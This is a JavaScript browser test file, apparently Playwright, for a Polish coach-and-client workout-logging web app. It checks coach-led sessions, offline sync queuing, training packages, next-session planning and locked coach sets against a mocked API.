    logs: [1, 2, 3].map(s => ({ id: 'ania|12|T1|1|' + s, tydzien: 12, jednostka: 'T1', data: day(-7), nr_cw: 1, cwiczenie: 'Przysiad tylny', seria: s, kg: 82.5, powt: 5, rpe: 8, wykonane: 'TAK', typ: '', zapisano: day(-7) + 'T17:00:00.000Z', notatka_trenera: '', komentarz_trenera: '' })),
    sessions: [{ id: 'ania|12|T1', tydzien: 12, jednostka: 'T1', data: day(-7), start: day(-7) + 'T16:00:00.000Z', rpe_sesji: 8 }] };
  const b64 = o => Buffer.from(JSON.stringify(o)).toString('base64url');
  const JWT = b64({ alg: 'none' }) + '.' + b64({ exp: Math.floor(Date.now() / 1000) + 3600, email: 't@example.com' }) + '.sig';
  const api = b => b.fn === 'getExNames' ? [['Wykrok w tył', '', 'pośladki']] : b.fn === 'trPlan' ? { n: 1, weeks: [13], rows: [{ week: 13, day: 'T1', order: 1, f: { kg: 87.5 } }] } : null;
  // bez biletu: karta logowania, nic nie idzie do API
  {
    const calls = []; const { ctx, p } = await page(calls, false, { data: LD, api });
    await p.goto(base + '?prowadz=ania'); await p.waitForSelector('#main a[href*="trener.html#prowadz/ania"]');
    assert.equal(calls.length, 0);
    await ctx.close();
  }
  for (const scheme of ['light', 'dark']) {
    const calls = []; const { ctx, p } = await page(calls, false, { data: LD, api, scheme });
    await ctx.addInitScript(j => { try { localStorage.setItem('tr_tok', j); localStorage.setItem('key', 'kmojklucz01'); } catch (e) {} }, JWT);
    await p.goto(base + '?prowadz=ania&j=13%7CT1'); await p.waitForSelector('.set[data-o="1"]');
    assert.match(await p.textContent('#eyebrow'), /Prowadzisz · Ania/);
    assert.equal(await p.isVisible('#live-back'), true);
    assert.equal(await p.isHidden('#nav [data-tab="dysp"]'), true);
    assert.equal(await p.isHidden('#nav [data-tab="trener"]'), true);
    await p.click('.set[data-o="1"][data-s="1"] .ok');
    await p.click('.tnote [data-tno]');                                            // notatka zwinięta do jednej linii (U8): dotknięcie otwiera pole
    await p.fill('.tnote textarea', 'Kolana lepiej. Zostajemy na 85.'); await p.click('[data-tnp="1"]'); await p.click('[data-tns]');
    await p.click('[data-tplan="1"]'); await p.fill('#tp-kg', '87,5'); await p.click('#tp-ok');
    await p.waitForTimeout(300);
    if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, `prowadz-${scheme}.png`) }); }
    await p.click('#fx-add'); await p.fill('#ed-q', 'wykr'); await p.waitForSelector('#ed-res [data-n]'); await p.click('#ed-res [data-n]'); await p.click('#ed-ok');
    await p.waitForFunction(() => document.querySelectorAll('.card[data-card]').length >= 3);
    for (const c of calls) { assert.equal(c.key, undefined, c.fn); assert.equal(c.as, 'ania', c.fn); assert.equal(c.token, JWT, c.fn); }
    const note = calls.find(c => c.fn === 'liveNote');
    assert.deepEqual(note.args[0], { week: 13, day: 'T1', order: 1, text: 'Kolana lepiej. Zostajemy na 85.', pub: true });
    const tp = calls.find(c => c.fn === 'trPlan');
    assert.equal(tp.args[0], 'ania'); assert.equal(tp.args[1].live, true); assert.deepEqual(tp.args[1].ex, [{ order: 1, kg: '87,5' }]);
    const ed = calls.find(c => c.fn === 'editPlan');
    assert.equal(ed.args[0].trainer, true); assert.equal(ed.args[0].name, 'Wykrok w tył');
    assert.equal(await p.evaluate(() => localStorage.getItem('key')), 'kmojklucz01');   // klucz trenera-klienta (własny trening) nietknięty
    assert.deepEqual(p.errors, []);
    await ctx.close();
  }
});

test('Prowadź: „wstecz” telefonu zamyka okno (np. „⋯” ćwiczenia) i zostaje przy kliencie, a nie wraca do panelu', async () => {
  const day = n => dayRel(n);
  const ex = (order, name, prio, kg) => ({ week: 13, day: 'T1', title: 'Nogi', date: day(0), order, name, prio, sets: 3, reps: '5', pct: null, kg, rpe: 8, note: '', extra: 1, drop: 0, block: 'B2' });
  const LD = { cfg: { name: 'Ania', pain: true, simple: false, extra: 1, swap: 'DOWOLNA', scale: 'RPE', edit: true, own: true, live: true },
    plan: [ex(1, 'Przysiad tylny', 'A', 85), ex(2, 'Martwy ciąg rumuński', 'B', 70)], logs: [], sessions: [] };
  const b64 = o => Buffer.from(JSON.stringify(o)).toString('base64url');
  const JWT = b64({ alg: 'none' }) + '.' + b64({ exp: Math.floor(Date.now() / 1000) + 3600, email: 't@example.com' }) + '.sig';
  const calls = []; const { ctx, p } = await page(calls, false, { data: LD });
  await ctx.addInitScript(j => { try { localStorage.setItem('tr_tok', j); } catch (e) {} }, JWT);
  await p.goto(base + 'manifest.json');                                  // strona „przed” = panel trenera
  await p.goto(base + '?prowadz=ania&j=13%7CT1'); await p.waitForSelector('.set[data-o="1"]');
  const live = () => p.evaluate(() => location.search.includes('prowadz=ania'));
  const more = async () => { await p.click('.card[data-card="1"] [data-more]'); await p.waitForSelector('#sheet:not([hidden])'); };
  // okno „⋯” → wstecz: okno zamknięte, dalej prowadzony trening
  await more();
  await p.goBack(); await p.waitForSelector('#sheet', { state: 'hidden' });
  assert.equal(await live(), true);
  // okno z okna („⋯” → Komentarz): jedno „wstecz” zamyka drugie okno
  await more(); await p.click('#sheet [data-mnote]'); await p.waitForSelector('#nt');
  await p.goBack(); await p.waitForSelector('#sheet', { state: 'hidden' });
  assert.equal(await live(), true);
  // zamknięcie przyciskiem nie zostawia pustego wpisu: następne „wstecz” wychodzi z prowadzenia jak dotąd
  await more(); await p.click('#sheet [data-close]'); await p.waitForSelector('#sheet', { state: 'hidden' });
  await p.waitForTimeout(100);
  assert.equal(await live(), true);
  await p.goBack(); await p.waitForURL(/manifest\.json$/);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('napis stanu (3.12, U2/U3/U24): godzina danych, brak połączenia z kolejką, okno „Połączenie”; w „Prowadź” seria zapisana przez klienta', async () => {
  const day = n => dayRel(n);
  const ex = (order, name, prio, kg) => ({ week: 13, day: 'T1', title: 'Nogi', date: day(0), order, name, prio, sets: 3, reps: '5', pct: null, kg, rpe: 8, note: '', extra: 1, drop: 0, block: 'B2' });
  const LD = { cfg: { name: 'Ania', pain: true, simple: false, extra: 1, swap: 'DOWOLNA', scale: 'RPE', edit: true, own: true, live: true },
    plan: [ex(1, 'Przysiad tylny', 'A', 85), ex(2, 'Martwy ciąg rumuński', 'B', 70)], logs: [], sessions: [] };
  const b64 = o => Buffer.from(JSON.stringify(o)).toString('base64url');
  const JWT = b64({ alg: 'none' }) + '.' + b64({ exp: Math.floor(Date.now() / 1000) + 3600, email: 't@example.com' }) + '.sig';
  const calls = []; let down = false;
  const { ctx, p } = await page(calls, false, { data: () => JSON.parse(JSON.stringify(LD)) });
  await ctx.addInitScript(j => { try { localStorage.setItem('tr_tok', j); } catch (e) {} }, JWT);
  await ctx.route('**/macros/**', r => down ? r.abort() : r.fallback());
  await p.goto(base + '?prowadz=ania&j=13%7CT1'); await p.waitForSelector('.set[data-o="1"]');
  // na bieżąco: kropka i godzina, bez pigułki ostrzeżenia
  await p.waitForFunction(() => document.querySelector('#sync').dataset.st === 'ok');
  assert.match(await p.innerText('#sync'), /^● \d\d:\d\d$/);                 // telefon: bez „Na bieżąco · ”
  assert.equal(await p.$eval('#sync', e => e.classList.contains('warn')), false);
  // klient zapisał serię u siebie: po odświeżeniu obwódka i dopisek przy tej serii
  LD.logs.push({ id: 'ania|13|T1|1|1', tydzien: 13, jednostka: 'T1', data: day(0), nr_cw: 1, cwiczenie: 'Przysiad tylny', seria: 1, kg: 85, powt: 5, rpe: 8, wykonane: 'TAK', typ: '', autor: 'klient' });
  await p.evaluate(() => refreshData());
  await p.waitForSelector('.set.fresh[data-o="1"][data-s="1"] + .fresh-n');
  assert.match(await p.textContent('.fresh-n'), /Ania · zapisane u siebie \d\d:\d\d/);
  // brak połączenia: zapis idzie do kolejki, napis = pigułka z liczbą zapisów
  down = true;
  await p.click('.set[data-o="1"][data-s="2"] .ok');
  await p.waitForFunction(() => document.querySelector('#sync').dataset.st === 'queue');
  assert.match(await p.textContent('#sync'), /^ ?1 zapis czeka$/);
  assert.equal(await p.$eval('#sync', e => e.classList.contains('warn')), true);
  // dotknięcie: okno z wyjaśnieniem; „Spróbuj teraz” bez sieci = komunikat, zapis dalej w kolejce
  await p.click('#sync'); await p.waitForSelector('#sheet:not([hidden]) #cn-try');
  assert.match(await p.textContent('#sheet'), /Zapisy czekają[\s\S]*1 zapis jest w telefonie[\s\S]*Wersja aplikacji/);
  await p.click('#cn-try'); await p.waitForFunction(() => /Spróbuj za chwilę/.test(document.querySelector('#toast').textContent));
  assert.equal(await p.evaluate(() => JSON.parse(localStorage.getItem('q_L_ania')).length), 1);
  // sieć wraca: kolejka wysłana, znowu kropka
  down = false;
  await p.click('#sync'); await p.click('#cn-try');
  await p.waitForFunction(() => document.querySelector('#sync').dataset.st === 'ok');
  assert.equal(await p.evaluate(() => JSON.parse(localStorage.getItem('q_L_ania') || '[]').length), 0);
  // iPad: z podpisem
  await p.setViewportSize({ width: 1180, height: 820 });
  assert.match(await p.textContent('#sync'), /Na bieżąco · \d\d:\d\d/);
  assert.ok(await p.isVisible('#sync .syl'));
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('PR 2 przeglądu UX (4.12): „⋯ → Popraw zapisane serie” i „Zmień plan…”, „seria w planie”, notatka przed 1. serią, „Zakończ” z niezapisanymi', async () => {
  const day = n => dayRel(n);
  const ex = (order, name, prio, kg, reps) => ({ week: 13, day: 'T1', title: 'Nogi', date: day(0), order, name, prio, sets: 3, reps, pct: null, kg, rpe: '', note: '', extra: 1, drop: 0, block: 'B2' });
  const LD = { cfg: { name: 'Ania', pain: true, simple: false, extra: 1, swap: 'DOWOLNA', scale: 'RPE', edit: true, own: true, live: true },
    plan: [ex(1, 'Przysiad tylny', 'A', 85, '5'), ex(2, 'Wykroki', 'B', 20, '8')],
    logs: [1, 2, 3].map(s => ({ id: 'ania|13|T1|1|' + s, tydzien: 13, jednostka: 'T1', data: day(0), nr_cw: 1, cwiczenie: 'Przysiad tylny', seria: s, kg: 85, powt: 5, rpe: 8, wykonane: 'TAK', typ: '', zapisano: day(0) + 'T07:00:00.000Z' })),
    sessions: [] };
  const b64 = o => Buffer.from(JSON.stringify(o)).toString('base64url');
  const JWT = b64({ alg: 'none' }) + '.' + b64({ exp: Math.floor(Date.now() / 1000) + 3600, email: 't@example.com' }) + '.sig';
  const calls = []; const { ctx, p } = await page(calls, false, { data: LD });
  await ctx.addInitScript(j => { try { localStorage.setItem('tr_tok', j); } catch (e) {} }, JWT);
  await p.goto(base + '?prowadz=ania&j=13%7CT1'); await p.waitForSelector('.set[data-o="2"]');
  if (await p.$('#fx')) await p.click('#fx-list');                                         // cała lista (przycisk w pasku kroków; w „⋯” tylko włączenie trybu skupienia)
  assert.match(await p.textContent('[data-tsets="2"][data-d="1"]'), /\+ seria w planie/);   // U7: zmiana planu, nie seria klienta
  // U1: przysiad ma zapisane serie → „Popraw zapisane serie” na górze „⋯”; wykroki bez zapisanych serii → tylko „Zmień plan…”
  await p.click('[data-more="1"]');
  assert.deepEqual(await p.$$eval('#sheet .opts .opt', a => a.slice(0, 2).map(b => b.dataset.mfix ? 'fix' : b.dataset.mplan ? 'plan' : b.textContent)), ['fix', 'plan']);
  await p.click('[data-mfix]');
  await p.waitForSelector('.card.fix[data-card="1"] .fixb');
  assert.equal(await p.$$eval('.card.fix .set:not([data-st=""]) input', a => a.filter(i => getComputedStyle(i).outlineStyle === 'dashed').length > 0), true);
  await p.click('[data-fixok]'); assert.equal(await p.$('.card.fix, .fixb'), null);
  await p.click('[data-more="2"]'); assert.equal(await p.$('[data-mfix]'), null);
  await p.click('[data-mplan]'); await p.waitForSelector('#tp-ok'); await p.click('#sheet [data-close]');
  // UX-07: notatka przed pierwszą serią czeka i idzie sama po zapisie serii (za logSet)
  await p.click('.tnote[data-tn="2"] [data-tno]');
  await p.fill('.tnote[data-tn="2"] textarea', 'kolano do środka');
  assert.equal(await p.textContent('.tnote[data-tn="2"] .tn-s'), 'Zapisze się razem z pierwszą serią.');
  await p.click('.tnote[data-tn="2"] [data-tns]');
  assert.match(await p.textContent('.tnote[data-tn="2"]'), /czeka na 1\. serię/);   // po zapisie zwinięta, z dopiskiem
  assert.equal(calls.some(c => c.fn === 'liveNote'), false);
  await p.click('.set[data-o="2"][data-s="1"] .ok');
  const ln = (await callsOf(calls, 'liveNote', 1))[0];
  assert.deepEqual([ln.order, ln.text, ln.pub], [2, 'kolano do środka', false]);
  assert.ok(calls.findIndex(c => c.fn === 'logSet') < calls.findIndex(c => c.fn === 'liveNote'));
  // U20: „Zakończ” przy niezapisanych seriach: najpierw co zostało i „Wróć do”, drugie dotknięcie zapisuje
  await p.click('#saveSess');
  await p.waitForSelector('.s-warn');
  assert.match(await p.textContent('.s-warn'), /Wykroki: 2 z 3 serii/);
  assert.equal(await p.textContent('#saveSess'), 'Zakończ mimo to');
  assert.equal(calls.some(c => c.fn === 'logSession'), false);
  if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, 'zakoncz-ostrzezenie-light.png') }); }
  await p.click('#sw-back'); assert.equal(await p.$('.s-warn'), null);
  assert.match(await p.textContent('#saveSess'), /^Zakończ i zapisz/);
  await p.click('#saveSess'); await p.click('#saveSess');
  await callsOf(calls, 'logSession', 1);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('PR 2 przeglądu UX (4.12): dystans w zwiniętej karcie, „Panel trenera” w „⋯”, „wstecz” przy zmianach w oknie', async () => {
  const day = n => dayRel(n);
  const D = { cfg: { name: 'Ola', pain: true, simple: false, extra: 1, scale: 'RPE', coach: true },
    plan: [{ week: 13, day: 'T1', title: 'Nogi', date: day(0), order: 1, name: 'Sanki', prio: 'B', sets: 2, reps: '20 m', pct: null, kg: 60, rpe: '', note: '', extra: 0, drop: 0, block: 'B2' },
      { week: 13, day: 'T1', title: 'Nogi', date: day(0), order: 2, name: 'Przysiad tylny', prio: 'A', sets: 3, reps: '5', pct: null, kg: 80, rpe: '', note: '', extra: 0, drop: 0, block: 'B2' }],
    logs: [1, 2].map(s => ({ id: 'ola|13|T1|1|' + s, tydzien: 13, jednostka: 'T1', data: day(0), nr_cw: 1, cwiczenie: 'Sanki', seria: s, kg: 60, powt: 20, rpe: 8, wykonane: 'TAK', typ: '', zapisano: day(0) + 'T07:00:00.000Z' })),
    sessions: [] };
  const calls = []; const { ctx, p } = await page(calls, false, { data: D });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="2"]');
  // UX-02: 2 × 20 m = 40 m, nie 60 kg × metry
  assert.match(await p.textContent('.card[data-card="1"] .fsum'), /2 z 2 serii · 40 m/);
  assert.doesNotMatch(await p.textContent('.card[data-card="1"] .fsum'), /kg/);
  assert.equal(await p.getAttribute('.set[data-o="1"][data-s="1"] .reps', 'aria-label'), 'metry');
  // U14: trener w swoim treningu ma „Panel trenera” także w „⋯”
  await p.click('#umore'); assert.equal(await p.getAttribute('#u-panel', 'href'), 'trener.html'); await p.click('#sheet [data-close]');
  // U22: „wstecz” przy wpisanym tekście nie zamyka okna od razu
  await p.click('[data-more="2"]'); await p.click('[data-mnote]'); await p.fill('#nt', 'bolało kolano');
  await p.evaluate(() => history.back());
  await p.waitForFunction(() => /„Wstecz” jeszcze raz/.test(document.querySelector('#toast').textContent));
  assert.equal(await p.isVisible('#nt'), true);
  await p.evaluate(() => history.back());
  await p.waitForFunction(() => document.querySelector('#sheet').hidden);
  assert.equal(calls.some(c => c.fn === 'logNote'), false);
  // bez zmian „wstecz” zamyka od razu
  await p.click('[data-more="2"]'); await p.evaluate(() => history.back());
  await p.waitForFunction(() => document.querySelector('#sheet').hidden);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('Prowadź, trening bez planu (P): „Zmień ćwiczenie” zmienia nazwę w jednostce (editUnit), także po dawnej zamianie, bez powodu', async () => {
  const day = n => dayRel(n);
  const LD = { cfg: { name: 'Kasia', pain: true, simple: false, extra: 1, swap: 'DOWOLNA', scale: 'RPE', edit: true, own: true, live: true },
    plan: [{ week: 1, day: 'P2', title: 'Trening z trenerem', date: day(0), order: 1, name: '3/4 Sit-Up', prio: 'A', sets: 3, reps: '12', pct: null, kg: 12, rpe: '', note: '', extra: 1, drop: 0, block: '', led: true }],
    logs: [{ id: 'kasia|1|P2|1|1', tydzien: 1, jednostka: 'P2', nr_cw: 1, cwiczenie: 'Goblet Squat', seria: 1, kg: 12, powt: 12, rpe: 7, wykonane: 'TAK', typ: '', zamiana: '3/4 Sit-Up → Goblet Squat | Inny powód' }], sessions: [] };
  const b64 = o => Buffer.from(JSON.stringify(o)).toString('base64url');
  const JWT = b64({ alg: 'none' }) + '.' + b64({ exp: Math.floor(Date.now() / 1000) + 3600, email: 't@example.com' }) + '.sig';
  const calls = []; const { ctx, p } = await page(calls, false, { data: LD,
    api: b => b.fn === 'editUnit' ? { ok: true, n: 1, weeks: [], rows: [{ order: 1, to: 1, name: 'Goblet Squat' }] } : b.fn === 'getExNames' ? [['Goblet Squat', '', 'uda']] : null });
  await ctx.addInitScript(j => { try { localStorage.setItem('tr_tok', j); } catch (e) {} }, JWT);
  await p.goto(base + '?prowadz=kasia&j=1%7CP2'); await p.waitForSelector('.set[data-o="1"]');
  await p.click('.card[data-card="1"] [data-more]'); await p.waitForSelector('#sheet [data-swap]');
  assert.match(await p.textContent('#sheet [data-swap]'), /Zmień ćwiczenie/);
  await p.click('#sheet [data-swap]'); await p.waitForSelector('#sw-q');
  assert.equal(await p.$('#sheet [data-why]'), null, 'bez powodu');
  await p.fill('#sw-q', 'Goblet'); await p.click('#sheet [data-to="Goblet Squat"]');
  await p.click('#sw-ok'); await p.waitForSelector('#sheet', { state: 'hidden' });
  assert.deepEqual(calls.find(c => c.fn === 'editUnit').args[0], { week: 1, day: 'P2', names: [{ order: 1, name: 'Goblet Squat' }], next: false });
  const ls = calls.filter(c => c.fn === 'logSet');
  assert.equal(ls.length, 1); assert.equal(ls[0].args[0].swap, ''); assert.equal(ls[0].args[0].name, 'Goblet Squat');   // dawna zamiana zdjęta z serii
  assert.match(await p.textContent('.card[data-card="1"] .cn, .card[data-card="1"] h3, .card[data-card="1"]'), /Goblet Squat/);
  assert.doesNotMatch(await p.textContent('.card[data-card="1"]'), /zamiast/);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('Pakiet treningów: „Zdejmij 1 trening z pakietu” w podsumowaniu prowadzonego treningu (logSession pkg), licznik u klienta tylko z cfg.pkg', async () => {
  const day = n => dayRel(n);
  const ex = (order, name, prio, kg) => ({ week: 13, day: 'T1', title: 'Nogi', date: day(0), order, name, prio, sets: 3, reps: '5', pct: null, kg, rpe: 8, note: '', extra: 1, drop: 0, block: 'B2' });
  const PK = { n: 10, left: 3, used: 7, from: day(-30), to: day(20), show: false };
  const LD = { cfg: { name: 'Ania', pain: true, simple: false, extra: 1, swap: 'DOWOLNA', scale: 'RPE', edit: true, own: true, live: true },
    plan: [ex(1, 'Przysiad tylny', 'A', 85), ex(2, 'Martwy ciąg rumuński', 'B', 70)], logs: [], sessions: [], pkg: PK };
  const b64 = o => Buffer.from(JSON.stringify(o)).toString('base64url');
  const JWT = b64({ alg: 'none' }) + '.' + b64({ exp: Math.floor(Date.now() / 1000) + 3600, email: 't@example.com' }) + '.sig';
  for (const [on, scheme] of [[true, 'light'], [false, 'dark']]) {
    const calls = []; const { ctx, p } = await page(calls, false, { data: LD, scheme });
    await ctx.addInitScript(j => { try { localStorage.setItem('tr_tok', j); localStorage.setItem('fx_L_ania', '0'); } catch (e) {} }, JWT);
    await p.goto(base + '?prowadz=ania&j=13%7CT1'); await p.waitForSelector('.set[data-o="1"]');
    await p.click('.set[data-o="1"][data-s="1"] .ok'); await p.evaluate(() => stopRest());
    assert.equal(await p.getAttribute('#pk-on', 'aria-pressed'), 'true');
    assert.match(await p.textContent('#pk-on'), /Zdejmij 1 trening z pakietu\s*zostanie 2 z 10 · ważny do/);
    if (!on) { await p.click('#pk-on'); assert.match(await p.textContent('#pk-on'), /nie zdejmuję/); assert.equal(await p.getAttribute('#pk-on', 'aria-pressed'), 'false'); }
    if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.locator('#pk-on').scrollIntoViewIfNeeded(); await p.screenshot({ path: path.join(SCREENS, `pakiet-prowadz-${scheme}.png`) }); }
    await endSess(p); await p.waitForTimeout(300);
    const s = calls.filter(c => c.fn === 'logSession').pop().args[0];
    assert.equal(s.pkg, on ? 1 : 0); assert.equal(s.title, 'Nogi');
    assert.deepEqual(p.errors, []);
    await ctx.close();
  }
  // klient bez pakietu w „Prowadź”: tylko informacja, pkg nie idzie
  {
    const calls = []; const { ctx, p } = await page(calls, false, { data: Object.assign({}, LD, { pkg: null }) });
    await ctx.addInitScript(j => { try { localStorage.setItem('tr_tok', j); localStorage.setItem('fx_L_ania', '0'); } catch (e) {} }, JWT);
    await p.goto(base + '?prowadz=ania&j=13%7CT1'); await p.waitForSelector('.set[data-o="1"]');
    await p.click('.set[data-o="1"][data-s="1"] .ok'); await p.evaluate(() => stopRest());
    assert.match(await p.textContent('.pkt-no'), /nie ma pakietu/);
    await endSess(p); await p.waitForTimeout(300);
    assert.equal(calls.filter(c => c.fn === 'logSession').pop().args[0].pkg, undefined);
    await ctx.close();
  }
  // klient: licznik w zakładce Trener tylko z cfg.pkg (trener włączył), bez przełącznika w podsumowaniu
  const CD = Object.assign({}, LD, { pkg: undefined, cfg: Object.assign({}, LD.cfg, { live: false, pkg: PK }) });
  for (const scheme of ['light', 'dark']) {
    const { ctx, p } = await page([], false, { data: CD, scheme });
    await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
    assert.equal(await p.$$eval('#pk-on, .pkt-no', a => a.length), 0);
    await p.click('#nav [data-tab="trener"]'); await p.waitForSelector('.pkc-c');
    assert.match(await p.textContent('.pkc-c'), /Twój pakiet\s*3\s*z 10 treningów\s*zostało · ważny do/);
    assert.equal(await p.$$eval('.pkc-c .pkc i', a => a.length), 10);
    if (process.env.SCREENS !== '0') await p.screenshot({ path: path.join(SCREENS, `pakiet-klient-${scheme}.png`) });
    assert.deepEqual(p.errors, []);
    await ctx.close();
  }
  {
    const { ctx, p } = await page([], false, { data: Object.assign({}, CD, { cfg: Object.assign({}, CD.cfg, { pkg: undefined }) }) });
    await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
    await p.click('#nav [data-tab="trener"]'); await p.waitForTimeout(200);
    assert.equal(await p.$$eval('.pkc-c', a => a.length), 0);
    await ctx.close();
  }
});

test('Prowadź → „Zaplanuj następną”: po zakończeniu ta sama jednostka w tyg. + 1, +2,5 kg po samych 🟢, poprawka, zapis w planie', async () => {
  const day = n => dayRel(n);
  const ex = (week, date, order, name, prio, kg) => ({ week, day: 'T1', title: 'Nogi', date, order, name, prio, sets: 3, reps: '5', pct: null, kg, rpe: 8, note: '', extra: 1, drop: 0, block: 'B2' });
  const lg = (o, name, s, kg, rpe) => ({ id: 'ania|13|T1|' + o + '|' + s, tydzien: 13, jednostka: 'T1', data: day(0), nr_cw: o, cwiczenie: name, seria: s, kg, powt: 5, rpe, wykonane: 'TAK', typ: '', zapisano: day(0) + 'T17:00:00.000Z', notatka_trenera: '', komentarz_trenera: '' });
  const LD = { cfg: { name: 'Ania', pain: true, simple: false, extra: 1, swap: 'DOWOLNA', scale: 'RPE', edit: true, own: true, live: true },
    plan: [ex(13, day(0), 1, 'Przysiad tylny', 'A', 85), ex(13, day(0), 2, 'Martwy ciąg rumuński', 'B', 70), ex(13, day(0), 3, 'Dead bug', 'K', 'BW')],
    logs: [1, 2, 3].map(s => lg(1, 'Przysiad tylny', s, 85, 7)).concat([lg(2, 'Martwy ciąg rumuński', 1, 70, 7), lg(2, 'Martwy ciąg rumuński', 2, 70, 9)]), sessions: [] };
  const b64 = o => Buffer.from(JSON.stringify(o)).toString('base64url');
  const JWT = b64({ alg: 'none' }) + '.' + b64({ exp: Math.floor(Date.now() / 1000) + 3600, email: 't@example.com' }) + '.sig';
  for (const scheme of ['light', 'dark']) {
    const calls = []; const { ctx, p } = await page(calls, false, { data: LD, scheme, api: b => b.fn === 'trNastepna' ? { mode: 'new', week: 14, n: 3 } : null });
    await ctx.addInitScript(j => { try { localStorage.setItem('tr_tok', j); } catch (e) {} }, JWT);
    await p.goto(base + '?prowadz=ania&j=13%7CT1'); await p.waitForSelector('.set[data-o="1"]', { state: 'attached' });
    await p.evaluate(() => { const b = document.querySelector('#saveSess'); b.click(); if (document.querySelector('.s-warn')) b.click(); });
    await p.waitForSelector('#sheet .nu');
    assert.match(await p.textContent('#sheet-t'), /Zaplanuj następną/);
    assert.match(await p.textContent('#sheet .sub'), /tydz\. 14/);
    assert.deepEqual(await p.$$eval('#sheet .nu', a => a.map(x => [x.querySelector('b').textContent, x.querySelector('.ch').textContent, x.querySelector('small').textContent])), [
      ['Przysiad tylny', '+2,5 kg', '3×5 · 85 → 87,5 kg · RPE 8 · dziś same 🟢'],
      ['Martwy ciąg rumuński', 'bez zmian', '3×5 · 70 kg · RPE 8 · dziś 🟢 🔴'],
      ['Dead bug', 'bez zmian', '3×5 · BW · RPE 8']]);
    assert.match(await p.textContent('#sheet'), /jeszcze nie ma: dopiszę ją do planu/);
    await p.click('#sheet .nu[data-nu="1"] > button'); await p.fill('#sheet .nu[data-nu="1"] input[data-f="kg"]', '72,5'); await p.fill('#sheet .nu[data-nu="1"] input[data-f="sets"]', '4');
    await p.press('#sheet .nu[data-nu="1"] input[data-f="sets"]', 'Tab');
    assert.equal(await p.textContent('#sheet .nu[data-nu="1"] .ch'), '+2,5 kg');                     // różnica po poprawce
    assert.match(await p.textContent('#sheet .nu[data-nu="1"] small'), /^4×5 · 72,5 kg/);
    if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, `zaplanuj-nastepna-${scheme}.png`) }); }
    assert.ok((await p.$$eval('#sheet .nu > button, #sheet .btn, #sheet .nu input', a => a.map(x => x.getBoundingClientRect().height))).every(h => h >= 44));   // cele dotyku
    await p.click('#nu-ok'); await p.waitForSelector('#sheet .dn-t');            // potem zwykłe „Trening zrobiony”
    const nx = calls.find(c => c.fn === 'trNastepna');
    assert.equal(nx.args[0], 'ania');
    assert.deepEqual(nx.args[1], { week: 13, day: 'T1', date: day(7), ex: [{ order: 1, sets: '3', reps: '5', kg: '87,5', rpe: '8' }, { order: 2, sets: '4', reps: '5', kg: '72,5', rpe: '8' }, { order: 3, sets: '3', reps: '5', kg: 'BW', rpe: '8' }] });
    assert.equal(calls.findIndex(c => c.fn === 'logSession') < calls.findIndex(c => c.fn === 'trNastepna'), true);
    assert.deepEqual(p.errors, []);
    await ctx.close();
  }
  // klient (bez trybu trenera) tego okna nie widzi
  const calls = []; const { ctx, p } = await page(calls, false, { data: Object.assign({}, LD, { cfg: Object.assign({}, LD.cfg, { live: false }) }) });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]', { state: 'attached' });
  await p.evaluate(() => { const b = document.querySelector('#saveSess'); b.click(); if (document.querySelector('.s-warn')) b.click(); }); await p.waitForSelector('#sheet .dn-t');
  assert.equal(await p.$('#sheet .nu'), null);
  await ctx.close();
});

test('Trening z trenerem (P…): serie trenera 🔒, klient dopisuje swoją, tag w Planie, nie wybiera go na start', async () => {
  const day = n => dayRel(n);
  const ex = (d, date, order, name, kg, o) => Object.assign({ week: 1, day: d, title: 'Dół', date, order, name, prio: 'A', sets: 2, reps: '5', pct: null, kg, rpe: 8, note: '', extra: 1, drop: 0, block: 'B1' }, o);
  const D = { cfg: { name: 'Maciek', pain: false, simple: true, extra: 1, swap: false, scale: 'RPE', edit: true, own: true },
    plan: [ex('S1', day(1), 1, 'Przysiad tylny', 80), ex('P1', day(0), 1, 'Z-Press', 30, { title: 'Trening z trenerem', block: '', led: true, sets: 5, reps: '12,12,9,8' })],
    logs: [12, 12, 9, 8].map((r, i) => ({ id: 'maciek|1|P1|1|' + (i + 1), tydzien: 1, jednostka: 'P1', data: day(0), nr_cw: 1, cwiczenie: 'Z-Press', seria: i + 1, kg: 30, powt: r, rpe: i > 1 ? 9 : '', wykonane: 'TAK', typ: '', zapisano: day(0) + 'T17:00:00.000Z' })),
    sessions: [{ id: 'maciek|1|P1', tydzien: 1, jednostka: 'P1', data: day(0), start: day(0) + 'T17:00:00.000Z', rpe_sesji: 9, samopoczucie: 4, prowadzil: 'trener' }] };
  const calls = []; const { ctx, p } = await page(calls, false, { data: D });
  await p.goto(base + '?k=kabc');
  await p.waitForSelector('.card[data-card]', { state: 'attached' }); await p.waitForTimeout(200);
  assert.doesNotMatch(await p.textContent('header'), /Trening z trenerem/, 'start: plan, nie trening z trenerem');
  await p.evaluate(() => { cur.week = 1; cur.day = 'P1'; renderTrening(); });
  assert.match(await p.textContent('.card.ledro'), /Trening z trenerem/);
  assert.equal(await p.$eval('#main', m => m.classList.contains('ro')), false);
  assert.equal(await p.$eval('#main', m => m.classList.contains('ledc')), true);
  assert.equal(await p.isVisible('#main .card.sess'), false, 'sesję zamknął trener: bez „Zakończ i zapisz”');
  assert.equal(await p.$('#umore'), null, 'bez „⋯” (Wyczyść trening skasowałby serie trenera)');
  assert.equal(await p.$$eval('#main .set.lk', r => r.length), 4, 'serie trenera zablokowane');
  assert.equal(await p.$eval('#main .set.lk', r => getComputedStyle(r).pointerEvents), 'none');
  assert.equal(await p.$('#main .set.lk .del'), null);
  await p.click('#main .set[data-o="1"][data-s="5"] .ok');                   // swoja seria: zapis jak zwykle
  await p.waitForTimeout(150);
